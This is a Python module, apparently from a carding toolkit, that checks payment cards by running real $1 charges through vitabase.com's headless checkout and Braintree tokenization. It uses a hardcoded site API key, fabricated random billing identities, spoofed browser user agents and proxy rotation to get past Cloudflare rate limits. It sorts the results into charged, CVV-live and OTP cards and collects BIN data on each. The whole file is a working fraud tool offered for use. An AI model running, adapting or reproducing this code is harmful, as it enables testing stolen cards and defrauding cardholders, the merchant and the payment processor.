"""braintree_1usd.py — Braintree $1 Charge (vitabase.com headless checkout).
MONTANA-compatible: returns {status, message, result_type, card_info, proxy_ip}.
"""
from __future__ import annotations

import base64
import json
import logging
import random
import re
import string
import time
import uuid

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

logger = logging.getLogger(__name__)

try:
    from gates.luma import get_cached_bin_info, format_proxy_for_requests, get_proxy_display_name, get_available_proxy, release_proxy
except Exception:
    def get_cached_bin_info(_): return {}
    def format_proxy_for_requests(_): return None
    def get_proxy_display_name(p): return p
    def get_available_proxy(ip_only=False): return None
    def release_proxy(p): pass

HTTP_TIMEOUT = (10, 25)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
]

PRODUCT_ID = 3298960
API_KEY = "d8761e2127e9a3342797abf0558b3569bb35d3f8836b9c80485ba250ee3aa744"

FIRST_NAMES = ["James", "John", "Robert", "Michael", "William", "David", "Richard", "Joseph", "Thomas", "Charles", "Emily", "Emma", "Olivia", "Ava"]
LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Wilson", "Taylor", "Anderson", "Thomas", "Jackson", "White"]
STREETS = ["Main St", "Oak Ave", "Maple Dr", "Cedar Ln", "Pine Rd", "Elm St"]
CITIES_STATES = [("Phoenix","AZ","850"),("Los Angeles","CA","900"),("Houston","TX","770"),("Chicago","IL","606"),("Dallas","TX","752")]

_CHARGED_KW = ("order placed","order success","payment success","payment successful","charged","captured","settled","result success","paid","payment complete")
_APPROVED_KW = (
    "insufficient_funds","insufficient funds",
    "incorrect_cvc","invalid_cvc","incorrect_cvv","invalid_cvv","security code",
    "incorrect_zip","zip_mismatch","avs","address mismatch","postal code",
    "3ds","3d secure","3d-secure","3d_secure",
    "authentication required","authentication_required",
    "challenge required","challenge_required",
    "verification required","verify card","acs challenge",
    "otp","requires_action","cardholder authentication required",
)
_DECLINED_KW = (
    "declined","do_not_honor","do not honor","expired","card_declined",
    "pickup_card","lost_card","stolen_card","fraud","call_issuer",
    "transaction_not_allowed","invalid_number","incorrect_number",
    "processing_error","generic_error","not permitted","not allowed",
)
_ERROR_KW = (
    "timeout","timed out","connection","proxy","tunnel","failed to","failed:",
    "network","dns","ssl","tls","http 5","http 4","unreachable","refused","reset by peer",
    "temporary payment error","temporary error","gateway_error","gateway error",
    "invalid payment method","invalid gateway","payment method not found",
    "payment_method","cart is empty","empty cart","invalid cart","invalid cart_token",
    "invalid amount","zero amount","amount mismatch","currency",
    "internal server","server error","unexpected error",
)


def _clean(msg, limit=150):
    """لا تقطع عند { — تخلّي النص كامل ونضيف."""
    s = re.sub(r"<[^>]+>", " ", str(msg or ""))
    s = re.sub(r"\s+", " ", s).strip()
    return s[:limit] if s else "Unknown"


def _extract_message(coj):
    """تسحب الرسالة الحقيقية من رد JSON (vitabase/braintree)."""
    if not isinstance(coj, dict):
        return ""
    # direct keys
    for key in ("message", "msg", "detail", "reason", "description", "decline_code", "code", "error_message"):
        v = coj.get(key)
        if v and not isinstance(v, (dict, list)):
            return str(v)
    # error dict
    err = coj.get("error")
    if isinstance(err, dict):
        for key in ("message", "description", "code", "decline_code", "reason"):
            v = err.get(key)
            if v:
                return str(v)
    elif isinstance(err, str) and err:
        return err
    # errors list (braintree style)
    errors = coj.get("errors")
    if isinstance(errors, list) and errors:
        first = errors[0]
        if isinstance(first, dict):
            return str(first.get("message") or first.get("code") or first)
        return str(first)
    # nested: data.error.message
    data = coj.get("data")
    if isinstance(data, dict):
        return _extract_message(data)
    return ""


def _classify(text):
    low = str(text or "").lower()
    if not low.strip():
        return "declined", "Empty response"
    for kw in _CHARGED_KW:
        if kw in low:
            if any(d in low for d in ("declined", "do_not_honor", "expired", "error")):
                break
            return "charged", _clean(text)
    for kw in _APPROVED_KW:
        if kw in low:
            return "approved", _clean(text)
    for kw in _DECLINED_KW:
        if kw in low:
            return "declined", _clean(text)
    for kw in _ERROR_KW:
        if kw in low:
            return "error", _clean(text)
    return "declined", _clean(text)


def _rand_billing():
    first = random.choice(FIRST_NAMES); last = random.choice(LAST_NAMES)
    email = "".join(random.choices(string.ascii_lowercase + string.digits, k=10)) + "@gmail.com"
    address = f"{random.randint(100,99999)} {random.choice(STREETS)}"
    city, state, zp = random.choice(CITIES_STATES)
    postcode = zp + str(random.randint(10, 99))
    phone = "+1" + "".join(random.choices(string.digits, k=10))
    billing = {"first_name": first, "last_name": last, "company": "", "address_1": address,
               "address_2": "", "city": city, "state": state, "postcode": postcode,
               "country": "US", "email": email, "phone": phone}
    shipping = {k: v for k, v in billing.items() if k not in ("email", "phone")}
    return billing, shipping


def _bin_info(cc):
    try:
        b = get_cached_bin_info(cc)
        return {"scheme": b.get("brand","Unknown"), "type": b.get("type","Unknown"),
                "country_full_name": b.get("country_name","Unknown"),
                "country_flag": b.get("country_flag","🌍"),
                "bank_name": b.get("bank","Unknown"), "level": b.get("level","Unknown"),
                "bin_format": b.get("bin_format", f"{cc[:6]} - Unknown")}
    except Exception:
        return {}


def _ret(status, message, result_type, card_info, proxy_display):
    return {"status": status, "message": message, "result_type": result_type,
            "card_info": card_info, "proxy_ip": proxy_display}


def braintree_1usd_check(ccx, proxy_str=None):
    """Braintree $1 charge — MONTANA-compatible dict."""
    using_default = False
    if proxy_str == "":
        proxy_str = None
    elif not proxy_str:
        proxy_str = get_available_proxy(ip_only=True)
        using_default = bool(proxy_str)

    proxy_display = "Direct"
    if proxy_str:
        try: proxy_display = get_proxy_display_name(proxy_str)
        except Exception: proxy_display = proxy_str

    try:
        parts = re.sub(r"[^0-9|]+", "", ccx).split("|")
        if len(parts) < 4:
            return _ret("declined", "INVALID_FORMAT", "ERROR", {}, proxy_display)
        cc, mm, yy, cvv = parts[0].strip(), parts[1].strip().zfill(2), parts[2].strip(), parts[3].strip()
        if len(yy) == 2: yy = "20" + yy[-2:]

        card_info = _bin_info(cc)

        session = requests.Session()
        session.trust_env = False
        session.verify = False
        if proxy_str:
            try:
                p = format_proxy_for_requests(proxy_str)
                if p: session.proxies.update(p)
            except Exception: pass

        ua = random.choice(USER_AGENTS)
        billing, shipping = _rand_billing()

        session.headers.update({
            "user-agent": ua,
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "accept-language": "en-US,en;q=0.9",
        })

        r1 = session.get("https://vitabase.com/product/digestive-enzyme", timeout=HTTP_TIMEOUT)
        if r1.status_code != 200:
            return _ret("error", f"init_http_{r1.status_code}", "ERROR", card_info, proxy_display)

        api_headers = {
            "accept": "application/json", "content-type": "application/json",
            "origin": "https://vitabase.com",
            "referer": "https://vitabase.com/product/digestive-enzyme",
            "user-agent": ua, "x-api-key": API_KEY,
        }
        cr = session.post("https://vitabase.com/headless-api/cart/create",
                          headers=api_headers, json={"user_id": "guest"}, timeout=HTTP_TIMEOUT)

        # ── Cloudflare rate limit check ──
        cr_body = (cr.text or "").lower()
        if (
            cr.status_code == 429
            or "error 1015" in cr_body
            or "rate limited" in cr_body
            or "imunify360" in cr_body
            or "access denied by imunify" in cr_body
        ):
            return _ret("error", "Bot protection (Imunify/CF)", "RATE_LIMIT", card_info, proxy_display)
        cj = cr.json() if cr.text else {}
        cart_token = cj.get("cart_token") or (cj.get("data") or {}).get("cart_token")
        if not cart_token:
            logger.warning(f"[bt1 DEBUG] cart_create body={cr.text[:300]}")
            return _ret("error", "no_cart_token", "ERROR", card_info, proxy_display)

        ar = session.post("https://vitabase.com/headless-api/cart/add",
                          headers=api_headers,
                          json={"cart_token": cart_token, "product_id": PRODUCT_ID, "quantity": 1,
                                "user_id": "guest", "autoship_flag": False},
                          timeout=HTTP_TIMEOUT)
        if ar.status_code not in (200, 201):
            logger.warning(f"[bt1 DEBUG] cart_add status={ar.status_code} body={ar.text[:500]}")
            return _ret("error", f"cart_add_{ar.status_code}", "ERROR", card_info, proxy_display)
        logger.info(f"[bt1 DEBUG] cart_add ok body={ar.text[:300]}")

        btr = session.get("https://vitabase.com/headless-api/braintree/client-token",
                          headers=api_headers, timeout=HTTP_TIMEOUT)
        if btr.status_code != 200:
            return _ret("error", f"bt_token_{btr.status_code}", "ERROR", card_info, proxy_display)
        bt_data = btr.json()
        logger.info(
            f"[bt1 DEBUG] client_token keys={list(bt_data.keys())} "
            f"captcha={bt_data.get('require_captcha')} "
            f"merchant_id={bt_data.get('merchant_id')} "
            f"3ds={bt_data.get('3ds') or bt_data.get('three_d_secure') or bt_data.get('threeds')}"
        )
        client_token = bt_data.get("client_token")
        if not client_token:
            return _ret("error", "no_braintree_token", "ERROR", card_info, proxy_display)
        if bt_data.get("require_captcha"):
            return _ret("error", "recaptcha_required", "ERROR", card_info, proxy_display)

        try:
            decoded = json.loads(base64.b64decode(client_token))
            auth_fp = decoded.get("authorizationFingerprint")
        except Exception as e:
            return _ret("error", f"bt_decode_fail: {e}", "ERROR", card_info, proxy_display)
        if not auth_fp:
            return _ret("error", "no_auth_fingerprint", "ERROR", card_info, proxy_display)

        gql_headers = {
            "accept": "*/*", "authorization": f"Bearer {auth_fp}",
            "braintree-version": "2018-05-10", "content-type": "application/json",
            "origin": "https://assets.braintreegateway.com",
            "referer": "https://assets.braintreegateway.com/", "user-agent": ua,
        }
        # ── local format validation BEFORE touching Braintree ──
        def _luhn(n):
            total, alt = 0, False
            for d in reversed(n):
                x = int(d)
                if alt:
                    x *= 2
                    if x > 9:
                        x -= 9
                total += x
                alt = not alt
            return total % 10 == 0

        if not _luhn(cc):
            return _ret("declined", "INVALID_CARD_NUMBER (Luhn)", "DECLINED",
                        card_info, proxy_display)
        try:
            exp_y, exp_m = int(yy), int(mm)
            now = time.localtime()
            if exp_y < now.tm_year or (exp_y == now.tm_year and exp_m < now.tm_mon):
                return _ret("declined", "EXPIRED CARD", "EXPIRED",
                            card_info, proxy_display)
            if not (1 <= exp_m <= 12):
                return _ret("declined", "INVALID_EXPIRY_MONTH", "DECLINED",
                            card_info, proxy_display)
        except Exception:
            return _ret("declined", "INVALID_EXPIRY_FORMAT", "DECLINED",
                        card_info, proxy_display)

        gql_payload = {
            "clientSdkMetadata": {"source": "client", "integration": "custom", "sessionId": str(uuid.uuid4())},
            "query": ("mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) "
                      "{ tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }"),
            "variables": {"input": {"creditCard": {"number": cc, "expirationMonth": mm, "expirationYear": yy, "cvv": cvv}, "options": {"validate": True}}},
            "operationName": "TokenizeCreditCard",
        }
        gr = session.post("https://payments.braintree-api.com/graphql", headers=gql_headers, json=gql_payload, timeout=HTTP_TIMEOUT)
        gj = gr.json() if gr.text else {}
        pn = (gj.get("data") or {}).get("tokenizeCreditCard", {}).get("token")
        if not pn:
            logger.warning(f"[bt1 DEBUG] tokenize body={gr.text[:400]}")
            real_msg = _extract_message(gj)
            text = real_msg or json.dumps(gj, default=str)[:500]
            st, msg = _classify(text)
            rt = "DECLINED" if st == "declined" else ("CCN" if st == "approved" else "ERROR")
            return _ret(st, msg or "tokenize failed", rt, card_info, proxy_display)

        co_headers = {
            "accept": "application/json", "content-type": "application/json",
            "origin": "https://checkout.vitabase.com", "referer": "https://checkout.vitabase.com/",
            "user-agent": ua, "x-api-key": API_KEY,
        }
        co_payload = {
            "cart_token": cart_token, "payment_method": "braintree_cc",
            "shipping_method": "free_shipping", "shipping_method_id": "free_shipping",
            "shipping_method_title": "Free Shipping", "shipping_total": "0",
            "billing": billing, "shipping": shipping,
            "ship_to_different_address": 0,
            "line_items": [{"product_id": PRODUCT_ID, "quantity": 1, "autoship_flag": False}],
            "payment_nonce": pn,
        }
        co = session.post("https://vitabase.com/headless-api/checkout",
                          headers=co_headers, json=co_payload, timeout=(10, 45))
        try:
            coj = co.json() if co.text else {}
        except json.JSONDecodeError:
            coj = {"message": (co.text or "")[:200]}

        # ← دي الـ debug اللي كنت عايزها
        logger.warning(f"[bt1 DEBUG] checkout status={co.status_code} body={co.text[:1500]}")

        # ── Cloudflare rate limit / 429 ──
        body_low = (co.text or "").lower()
        is_cf_limit = (
            co.status_code == 429
            or "error 1015" in body_low
            or "rate limited" in body_low
            or "cloudflare_error" in body_low
            or '"status":429' in body_low
        )
        if is_cf_limit:
            return _ret(
                "error",
                "Cloudflare 1015 rate limited",
                "RATE_LIMIT",
                card_info,
                proxy_display,
            )

        if co.status_code >= 500:
            return _ret("error", f"upstream_{co.status_code}", "ERROR", card_info, proxy_display)

        # ── hint للـ charged ──
        hint = ""
        order = coj.get("order") if isinstance(coj.get("order"), dict) else {}
        if (coj.get("success") is True or coj.get("status") in ("success","completed","processing","paid")
                or coj.get("order_id") or order.get("id") or coj.get("payment_status") in ("paid","completed","success")):
            oid = str(coj.get("order_id") or order.get("id") or "")
            hint = f"order success payment successful charged {oid}"

        # ── الرسالة الحقيقية من JSON ──
        real_msg = _extract_message(coj)
        text_for_classify = f"{hint} {real_msg}".strip()
        if not text_for_classify:
            text_for_classify = json.dumps(coj, default=str)[:500]

        st, msg = _classify(text_for_classify)

        if "captcha" in text_for_classify.lower() or "recaptcha" in text_for_classify.lower():
            return _ret("error", msg or "captcha", "ERROR", card_info, proxy_display)

        if st == "charged":
            oid = str(coj.get("order_id") or order.get("id") or "")
            display = f"Charged $1 ({oid})" if oid else (msg or "Charged $1")
            return _ret("approved", _clean(display), "CHARGE", card_info, proxy_display)

        if st == "approved":
            low = (msg or "").lower()
            if any(k in low for k in ("3d secure", "3ds", "3d-secure",
                                       "otp", "authentication", "challenge",
                                       "verification required", "verify card")):
                return _ret("approved", msg, "OTP", card_info, proxy_display)
            return _ret("approved", msg, "CVV", card_info, proxy_display)
        if st == "error":
            return _ret("error", msg, "ERROR", card_info, proxy_display)
        return _ret("declined", msg, "DECLINED", card_info, proxy_display)

    except requests.Timeout:
        return _ret("error", "timeout", "ERROR", {}, proxy_display)
    except requests.RequestException as e:
        return _ret("error", str(e)[:120], "ERROR", {}, proxy_display)
    except Exception as e:
        return _ret("error", str(e)[:120], "ERROR", {}, proxy_display)
    finally:
        if using_default and proxy_str:
            try: release_proxy(proxy_str)
            except Exception: pass
def braintree_1usd_with_retry(ccx, proxy_str=None, max_attempts=3):
    """
    Braintree $1 Charge مع Direct-first escalation:

    - proxy_str="" → Direct إجباري فقط (بدون retry)
    - proxy_str="ip:port" → بروكسي محدد فقط (بدون retry)
    - proxy_str=None → ذكي:
        1) جرّب Direct الأول
        2) لو رد Cloudflare 1015 → جرّب بروكسيات المستخدم
        3) لو كل البروكسيات فشلت (timeout/conn) → ارجع نتيجة Direct
    """
    # Direct إجباري
    if proxy_str == "":
        return braintree_1usd_check(ccx, "")

    # بروكسي محدد
    if proxy_str:
        return braintree_1usd_check(ccx, proxy_str)

    # ── Smart mode: Direct أول ──
    direct_result = braintree_1usd_check(ccx, "")
    direct_type = direct_result.get("result_type", "")

    # لو Direct رد نتيجة حقيقية (declined/approved/charged) → ارجعها فوراً
    if direct_type not in ("RATE_LIMIT", "ERROR"):
        return direct_result

    # لو Direct رد rate limit → ننتقل للبروكسيات
    if direct_type == "RATE_LIMIT":
        logger.warning("[bt1 RETRY] Direct hit Cloudflare 1015 — escalating to proxies")
    else:
        # error تاني (timeout/conn من Direct نفسه) — برضه نجرّب البروكسي
        logger.warning(f"[bt1 RETRY] Direct returned error: {direct_result.get('message','')[:60]} — trying proxies")

    # ── جرّب بروكسيات ──
    tried = set()
    last_proxy_result = None
    for attempt in range(max_attempts):
        p = get_available_proxy(ip_only=True)
        if not p or p in tried:
            break
        tried.add(p)

        result = braintree_1usd_check(ccx, proxy_str=p)
        try:
            release_proxy(p)
        except Exception:
            pass

        last_proxy_result = result
        rtype = result.get("result_type", "")
        msg = (result.get("message") or "").lower()

        # نتيجة حقيقية من البروكسي → ارجعها
        if rtype not in ("RATE_LIMIT", "ERROR"):
            logger.info(f"[bt1 RETRY] proxy {p[:35]}... returned real result: {rtype}")
            return result

        # البروكسي فشل (timeout/conn) → اللي بعده
        if any(k in msg for k in ("timeout", "timed out", "connection", "proxy", "tunnel", "reset")):
            logger.warning(f"[bt1 RETRY] attempt {attempt+1} proxy {p[:35]}... → {msg[:50]}")
            continue

        # rate limit من البروكسي كمان → اللي بعده
        if rtype == "RATE_LIMIT":
            logger.warning(f"[bt1 RETRY] proxy {p[:35]}... also rate limited")
            continue

        return result

    # ── كل البروكسيات فشلت → ارجع نتيجة Direct (أفضل من لا شيء) ──
    logger.warning("[bt1 RETRY] All proxies failed — returning Direct result")
    return direct_result
if __name__ == "__main__":
    import sys
    raw = sys.argv[1] if len(sys.argv) > 1 else input("CC|MM|YY|CVV: ").strip()
    px = sys.argv[2] if len(sys.argv) > 2 else None
    logging.basicConfig(level=logging.DEBUG, format="%(asctime)s | %(levelname)s | %(message)s")
    result = braintree_1usd_check(raw, px)
    print("\n=== RESULT ===")
    print("STATUS:", result["status"])
    print("TYPE:", result["result_type"])
    print("MESSAGE:", result["message"])
    print("PROXY:", result["proxy_ip"])